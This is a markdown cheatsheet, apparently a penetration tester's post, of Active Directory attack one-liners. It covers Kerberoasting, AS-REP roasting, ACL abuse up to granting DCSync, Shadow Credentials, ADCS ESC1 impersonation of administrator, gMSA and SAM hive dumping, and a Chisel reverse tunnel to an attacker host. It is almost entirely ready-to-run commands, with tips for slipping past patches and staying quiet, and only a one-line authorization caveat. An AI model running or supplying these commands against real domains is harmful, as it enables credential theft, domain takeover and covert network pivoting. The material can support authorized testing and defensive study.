---
title: "AD Attack Primitives Cheatsheet"
description: "Quick reference for the Kerberos, ACL, and ADCS techniques I reach for most — with the one-liners."
category_label: "Cheatsheet"
---

A condensed reference for the Active Directory primitives that show up again and
again. Commands assume NetExec (`nxc`), Impacket, Certipy, and bloodyAD. Techniques
only — run them only against systems you're authorized to test.

## Kerberos roasting

| Technique | Needs | One-liner |
|---|---|---|
| AS-REP roast | user without pre-auth | `nxc ldap <dc> -u <u> -p <p> --asreproast .` |
| Kerberoast | any domain user | `nxc ldap <dc> -u <u> -p <p> --kerberoasting .` |
| Targeted Kerberoast | `GenericWrite` over target | `targetedKerberoast.py -d <dom> -u <u> -p <p> --use-ldaps` |
| Timeroast | unauth, NTP (123/UDP) | `nxc smb <dc> -u '' -p '' -M timeroast` |

Crack TGS/AS-REP with John or hashcat (`-m 31300` for timeroast hashes). If a hash
is AES-256 (`etype 18`) it likely won't crack — pivot to Shadow Credentials.

## ACL abuse (BloodHound → action)

- **ForceChangePassword** → `net rpc password "<target>" "<new>" -U "<dom>"/"<you>"%"<pass>" -S "<dom>"`
- **AddSelf / group write** → `net rpc group addmem "<group>" "<you>" -U "<dom>"/"<you>"%<pass> -S "<dom>"`
- **GenericWrite over user** → targeted Kerberoast, or Shadow Credentials.
- **userAccountControl: WRITE** → add `DONT_REQ_PREAUTH` (AS-REP) or clear `ACCOUNTDISABLE` with bloodyAD.
- **logonHours: WRITE** → `bloodyAD ... set object <u> logonHours -v '////...' --b64` to lift time restrictions.
- **WriteDacl on domain root** → grant DCSync: `impacket-dacledit -action write -rights DCSync -principal <you> -target-dn 'DC=dom,DC=local' <dom>/<you>:<pass>`

## Shadow Credentials

With write access (`GenericWrite`/`GenericAll`/`AddKeyCredentialLink`) over a target,
inject a key into `msDS-KeyCredentialLink` and authenticate via PKINIT:

```bash
certipy-ad shadow auto -u <you>@<dom> -p <pass> -account <target> -dc-ip <dc>
```

Quieter than a password reset, survives password changes, and sidesteps uncrackable hashes.

## AD CS (ESC1)

```bash
certipy-ad find -u <u> -p <p> -dc-ip <dc> -target <dc-fqdn> -vulnerable
certipy-ad req  -u <u> -p <p> -dc-ip <dc> -target <dc-fqdn> -ca <CA> -template <tmpl> \
  -upn administrator@<dom> -ns <dc> -ldap-port 389 -sid <admin-SID>
certipy-ad auth -pfx administrator.pfx -dc-ip <dc>
```

- Use `-ldap-port 389` when RPC times out (dynamic high ports blocked).
- Add `-sid` to beat the "Object SID mismatch" from modern DC patches.

## gMSA

```bash
nxc ldap <dc-fqdn> -u <u> -p <p> --gmsa      # with ReadGMSAPassword over the account
```

## SeBackupPrivilege → local SAM

```bash
reg save HKLM\SAM sam.save & reg save HKLM\SYSTEM system.save
impacket-secretsdump -sam sam.save -system system.save LOCAL
```

Works even when `whoami /priv` shows the privilege as *Disabled*.

## Pivoting (Chisel)

```bash
# attacker
chisel server -p 8000 --reverse
# victim
./chisel.exe client <attacker-ip>:8000 R:<port>:127.0.0.1:<port>
```
